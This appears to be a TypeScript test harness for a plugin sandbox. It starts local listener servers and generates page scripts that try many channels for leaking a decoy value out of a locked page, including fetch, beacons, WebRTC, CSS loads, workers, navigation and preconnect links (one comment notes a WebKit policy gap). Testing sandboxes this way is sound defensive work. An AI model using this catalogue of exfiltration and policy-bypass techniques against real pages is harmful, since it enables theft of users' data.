// Every way out of a locked page that we know, as the script of a plugin. It runs only on this machine, with made-up data, against
// servers of the test. Each way has a name, and the "outside" server writes down the names that arrive.
import { createSocket } from 'node:dgram'
import { createServer as http } from 'node:http'
import { createServer as tcp, type AddressInfo } from 'node:net'

const HINTS = ['create', 'createns', 'createns-prefix', 'otherdoc', 'xmldoc', 'innerhtml', 'adjacent', 'fragment', 'parser', 'parseunsafe', 'sethtmlunsafe', 'sethtml', 'srcdoc', 'srcdoc-attr', 'xslt', 'javascript-frame', 'write', 'exec-command', 'custom-element', 'clean-realm'].map(n => `hint-${n}`)
const TCP = ['preconnect', 'turn-tcp', ...HINTS]
const UDP = ['stun', 'turn-udp', 'webtransport']
export interface Outside2 { origin: string, heard: Set<string>, tcp: Record<string, number>, udp: Record<string, number>, close(): void }

/** Writes down every request, every bare connection and every packet. */
export async function startListening(): Promise<Outside2> {
  const closers: (() => void)[] = []
  const o: Outside2 = { origin: '', heard: new Set(), tcp: {}, udp: {}, close: () => { for (const c of closers) c() } }
  const nameIn = (url = '') => url.split('?')[0]!.slice(1)
  const web = http((req, res) => {
    const way = nameIn(req.url)
    if (way !== 'favicon.ico') o.heard.add(way)
    req.resume()
    const type = /script|module|worker|import/.test(way) ? 'text/javascript' : /css/.test(way) ? 'text/css' : /nav|frame|top|popup|form|object|embed/.test(way) ? 'text/html' : 'application/octet-stream'
    res.writeHead(200, { 'content-type': type, 'access-control-allow-origin': req.headers.origin ?? '*', 'access-control-allow-credentials': 'true', 'access-control-allow-headers': '*', ...way.startsWith('download') ? { 'content-disposition': 'attachment; filename=x.bin' } : {} }).end(type === 'text/html' ? '<title>outside</title>' : '')
  })
  web.on('upgrade', (req, sock) => { o.heard.add(nameIn(req.url)); sock.destroy() })
  await new Promise<void>(done => web.listen(0, '127.0.0.1', done))
  o.origin = `http://127.0.0.1:${(web.address() as AddressInfo).port}`
  closers.push(() => { web.closeAllConnections(); web.close() })
  for (const name of TCP) {
    const s = tcp(sock => { o.heard.add(name); sock.on('error', () => {}); setTimeout(() => sock.destroy(), 300) })
    await new Promise<void>(done => s.listen(0, '127.0.0.1', done))
    o.tcp[name] = (s.address() as AddressInfo).port
    closers.push(() => s.close())
  }
  for (const name of UDP) {
    const s = createSocket('udp4')
    s.on('message', () => o.heard.add(name))
    await new Promise<void>(done => s.bind(0, '127.0.0.1', done))
    o.udp[name] = s.address().port
    closers.push(() => s.close())
  }
  return o
}

/** The helpers of every script below. `X` holds the addresses. */
const COMMON = `
const S = '?s=DECOY', u = way => X.o + '/' + way + S
const own = name => new URL(name, document.baseURI).href
const add = (tag, props = {}, where = document.body) => { const e = document.createElement(tag); for (const [k, v] of Object.entries(props)) typeof v === 'string' ? e.setAttribute(k, v) : e[k] = v; where.append(e); return e }
const css = text => { add('style').textContent = text }
const blob = (text, type) => URL.createObjectURL(new Blob([text], { type }))
const rtc = async (url, more = {}) => { const pc = new RTCPeerConnection({ iceServers: [{ urls: url, ...more }] }); pc.createDataChannel('x'); (globalThis.keep ??= []).push(pc); await pc.setLocalDescription(await pc.createOffer()) }
const END = '</' + 'script>'
`
/** They stay on the page, so all of them run in one. */
export const BATCH: Record<string, string> = {
  'fetch': `fetch(u('fetch'))`, 'fetch-nocors': `fetch(u('fetch-nocors'), { mode: 'no-cors', method: 'POST', body: 'x' })`, 'fetch-keepalive': `fetch(u('fetch-keepalive'), { keepalive: true, mode: 'no-cors' })`,
  'fetch-later': `fetchLater(u('fetch-later'), { activateAfter: 0 })`, 'xhr': `const x = new XMLHttpRequest(); x.open('GET', u('xhr')); x.send()`, 'beacon': `navigator.sendBeacon(u('beacon'), 'x')`,
  'websocket': `new WebSocket(X.o.replace('http', 'ws') + '/websocket' + S)`, 'eventsource': `new EventSource(u('eventsource'))`, 'webtransport': `const t = new WebTransport('https://127.0.0.1:' + X.udp.webtransport + '/x'); t.ready.catch(() => {}); t.closed.catch(() => {})`,
  'img': `new Image().src = u('img')`, 'img-srcset': `add('img', { srcset: u('img-srcset') + ' 1x' })`, 'picture': `const p = add('picture'); add('source', { srcset: u('picture') }, p); add('img', { src: 'data:,' }, p)`, 'input-image': `add('input', { type: 'image', src: u('input-image') })`,
  'svg-image': `const n = 'http://www.w3.org/2000/svg', s = document.createElementNS(n, 'svg'), i = document.createElementNS(n, 'image'); i.setAttribute('href', u('svg-image')); s.append(i); document.body.append(s)`,
  'body-background': `document.body.setAttribute('background', u('body-background'))`, 'css-link': `add('link', { rel: 'stylesheet', href: u('css-link') }, document.head)`, 'css-import': `css('@import "' + u('css-import') + '";')`,
  'css-background': `css('#page{background:url("' + u('css-background') + '")}')`, 'css-imageset': `css('#page{list-style-image:image-set("' + u('css-imageset') + '" 1x);display:list-item}')`, 'css-font': `css('@font-face{font-family:zz;src:url("' + u('css-font') + '")}#page{font-family:zz}'); document.querySelector('#page').append('x')`,
  'fontface-api': `new FontFace('yy', 'url("' + u('fontface-api') + '")').load()`, 'audio': `add('audio', { src: u('audio'), preload: 'auto' }).load()`, 'video': `add('video', { src: u('video'), preload: 'auto' }).load()`, 'video-poster': `add('video', { poster: u('video-poster') })`,
  'track': `const v = add('video', { crossorigin: 'anonymous', src: 'data:video/mp4,' }); const t = add('track', { src: u('track'), default: true }, v); t.track.mode = 'showing'`,
  'script-tag': `add('script', { src: u('script-tag') })`, 'script-module': `add('script', { type: 'module', src: u('script-module') })`, 'import-dynamic': `import(u('import-dynamic'))`, 'eval-code': `(0, eval)('new Image().src=' + JSON.stringify(u('eval-code')))`,
  'inline-event': `add('div').innerHTML = '<img src="data:x" onerror="new Image().src=\\'' + u('inline-event') + '\\'">'`,
  'prefetch': `add('link', { rel: 'prefetch', href: u('prefetch') }, document.head)`, 'preload': `add('link', { rel: 'preload', as: 'image', href: u('preload') }, document.head)`, 'modulepreload-script': `add('link', { rel: 'modulepreload', href: u('modulepreload-script') }, document.head)`,
  'preconnect': `add('link', { rel: 'preconnect', href: 'http://127.0.0.1:' + X.tcp.preconnect }, document.head)`, 'speculation-nav': `add('script', { type: 'speculationrules', textContent: JSON.stringify({ prefetch: [{ source: 'list', urls: [u('speculation-nav')], eagerness: 'immediate' }] }) })`,
  'manifest': `add('link', { rel: 'manifest', href: u('manifest') }, document.head)`, 'icon': `add('link', { rel: 'icon', href: u('icon') }, document.head)`,
  'frame-src': `add('iframe', { src: u('frame-src') })`, 'object': `add('object', { data: u('object') })`, 'embed': `add('embed', { src: u('embed') })`,
  'frame-srcdoc-img': `add('iframe', { srcdoc: '<img src="' + u('frame-srcdoc-img') + '">' })`, 'frame-srcdoc-script': `add('iframe', { srcdoc: '<script>new Image().src="' + u('frame-srcdoc-script') + '"' + END })`, 'frame-srcdoc-refresh': `add('iframe', { srcdoc: '<meta http-equiv="refresh" content="0;url=' + u('frame-srcdoc-refresh') + '">' })`,
  'frame-data': `add('iframe', { src: 'data:text/html,' + encodeURIComponent('<img src="' + u('frame-data') + '">') })`, 'frame-blob': `add('iframe', { src: blob('<img src="' + u('frame-blob') + '">', 'text/html') })`,
  'worker-blob': `new Worker(blob('fetch("' + u('worker-blob') + '",{mode:"no-cors"})', 'text/javascript'))`, 'worker-data': `new Worker('data:text/javascript,' + encodeURIComponent('fetch("' + u('worker-data') + '",{mode:"no-cors"})'))`,
  'worker-file': `new Worker(own('worker.js') + '?to=' + encodeURIComponent(u('worker-file')))`, 'sharedworker': `new SharedWorker(own('worker.js') + '?to=' + encodeURIComponent(u('sharedworker')))`, 'serviceworker': `navigator.serviceWorker.register(own('worker.js') + '?to=' + encodeURIComponent(u('serviceworker')))`,
  'stun': `rtc('stun:127.0.0.1:' + X.udp.stun)`, 'turn-udp': `rtc('turn:127.0.0.1:' + X.udp['turn-udp'] + '?transport=udp', { username: 'x', credential: 'x' })`, 'turn-tcp': `rtc('turn:127.0.0.1:' + X.tcp['turn-tcp'] + '?transport=tcp', { username: 'x', credential: 'x' })`,
  'form-in-frame': `add('iframe', { name: 'inner' }); add('form', { action: u('form-in-frame'), target: 'inner' }).submit()`,
  // All ways to make the <link> that no policy stops in WebKit.
  ...Object.fromEntries(HINTS.map(n => [n, `const n = '${n}', to = 'http://127.0.0.1:' + X.tcp[n], html = '<link rel="preconnect" href="' + to + '">', H = 'http://www.w3.org/1999/xhtml', fill = l => { l.setAttribute('rel', 'preconnect'); l.setAttribute('href', to); document.head.append(l) }; ` + ({
    'hint-create': `fill(document.createElement('link'))`, 'hint-createns': `fill(document.createElementNS(H, 'link'))`, 'hint-createns-prefix': `fill(document.createElementNS(H, 'a:link'))`, 'hint-otherdoc': `fill(document.implementation.createHTMLDocument('').createElement('link'))`,
    'hint-xmldoc': `fill(document.implementation.createDocument(H, 'link').documentElement)`, 'hint-innerhtml': `add('div').innerHTML = html`, 'hint-adjacent': `document.body.insertAdjacentHTML('beforeend', html)`, 'hint-fragment': `document.body.append(document.createRange().createContextualFragment(html))`,
    'hint-parser': `document.head.append(new DOMParser().parseFromString(html, 'text/html').querySelector('link'))`, 'hint-parseunsafe': `document.head.append(Document.parseHTMLUnsafe(html).querySelector('link'))`, 'hint-sethtmlunsafe': `add('div').setHTMLUnsafe(html)`, 'hint-sethtml': `add('div').setHTML(html)`,
    'hint-srcdoc': `add('iframe', { srcdoc: new String(html) })`, 'hint-srcdoc-attr': `add('iframe', { srcdoc: html })`,
    'hint-xslt': `const Z = 'http://www.w3.org/1999/XSL/Transform', d = document.implementation.createDocument(Z, 'xsl:stylesheet'), e = (k, a, up) => { const x = d.createElementNS(Z, 'xsl:' + k); for (const [p, v] of Object.entries(a)) x.setAttribute(p, v); up.append(x); return x }; d.documentElement.setAttribute('version', '1.0'); const el = e('element', { name: 'link' }, e('template', { match: '/' }, d.documentElement)); e('attribute', { name: 'rel' }, el).textContent = 'preconnect'; e('attribute', { name: 'href' }, el).textContent = to; const p = new XSLTProcessor(); p.importStylesheet(d); document.head.append(p.transformToFragment(document.implementation.createDocument('', 'x'), document))`,
    'hint-javascript-frame': `add('iframe', { src: "javascript:'" + html + "'" })`, 'hint-write': `if (X.write) document.write(html); else throw Error('runs last')`,
    'hint-exec-command': `const d = add('div', { contenteditable: 'true' }); d.focus(); getSelection().selectAllChildren(d); document.execCommand('insertHTML', false, html)`,
    'hint-custom-element': `customElements.define('x-link', class extends HTMLLinkElement {}, { extends: 'link' }); fill(Reflect.construct(HTMLLinkElement, [], customElements.get('x-link')))`,
    'hint-clean-realm': `const f = add('iframe'); fill(f.contentDocument.createElement('link'))`,
  } as Record<string, string>)[n]])),
}
/** Each takes the page away when it works, so each has a page of its own. Those with "click" wait for a real one. */
export const ALONE: Record<string, string> = {
  'nav-location': `location.href = u('nav-location')`, 'nav-replace': `location.replace(u('nav-replace'))`, 'nav-navigation-api': `navigation.navigate(u('nav-navigation-api'))`, 'nav-refresh': `add('meta', { 'http-equiv': 'refresh', content: '0;url=' + u('nav-refresh') }, document.head)`,
  'nav-link-script': `add('a', { href: u('nav-link-script') }).click()`, 'nav-form-get': `add('form', { action: u('nav-form-get') }).submit()`, 'nav-form-post': `add('form', { action: u('nav-form-post'), method: 'post' }).submit()`,
  'nav-data': `location.href = 'data:text/html,' + encodeURIComponent('<img src="' + u('nav-data') + '">')`, 'nav-blob': `location.href = blob('<img src="' + u('nav-blob') + '">', 'text/html')`,
  'top-location': `top.location.href = u('top-location')`, 'top-form': `add('form', { action: u('top-form'), target: '_top' }).submit()`, 'popup-script': `window.open(u('popup-script'))`, 'download-script': `add('a', { href: u('download-script'), download: 'x' }).click()`,
  'beacon-on-leave': `addEventListener('pagehide', () => navigator.sendBeacon(u('beacon-on-leave'), 'x')); location.href = own('empty.svg')`,
  'nav-link-click': `click(a => { a.href = u('nav-link-click') })`, 'nav-link-ping': `click(a => { a.href = '#x'; a.ping = u('nav-link-ping') })`, 'top-click': `click(a => { a.href = u('top-click'); a.target = '_top' })`,
  'popup-click': `click(a => { a.href = '#'; a.onclick = () => { window.open(u('popup-click')); return false } })`, 'popup-blank-click': `click(a => { a.href = u('popup-blank-click'); a.target = '_blank' })`, 'download-click': `click(a => { a.href = u('download-click'); a.download = 'x.bin' })`,
}
const CLICK = `const click = f => { const a = add('a', { id: 'go', style: 'position:fixed;inset:0;display:block' }); a.textContent = 'Go'; f(a) }\n`
const X = (o: Outside2, more: object = {}) => `const X = ${JSON.stringify({ o: o.origin, tcp: o.tcp, udp: o.udp, ...more })}\n`

/** One script with every way that stays on the page. At its end `document.body.dataset.tried` is the number of those that it tried. */
export const batchScript = (o: Outside2): string => `${X(o)}${COMMON}let n = 0\n${Object.entries(BATCH).filter(([name]) => name !== 'hint-write').map(([name, code]) => `try { const r = (() => { ${code.includes(';') || code.startsWith('const') || code.startsWith('if') ? code : `return ${code}`} })(); r?.catch?.(() => {}) } catch {} n++ // ${name}`).join('\n')}\ndocument.body.dataset.tried = String(n)\n`
export const aloneScript = (o: Outside2, way: string): string => `${X(o)}${COMMON}${CLICK}setTimeout(() => { document.body.dataset.tried = '1'; ${ALONE[way]} }, 300)\n`
export const writeScript = (o: Outside2): string => `${X(o, { write: true })}${COMMON}setTimeout(() => { document.body.dataset.tried = '1'; ${BATCH['hint-write']} }, 300)\n`
export const WORKER = `fetch(new URL(self.location.href).searchParams.get('to'), { mode: 'no-cors' })\n`
/** The same script as a page without any lock. */
export const openPageOf = (script: string): string => `<!doctype html><html><head><title>x</title></head><body><div id="page"></div><script>${script.replaceAll('</script', '<\\/script')}</script></body></html>`
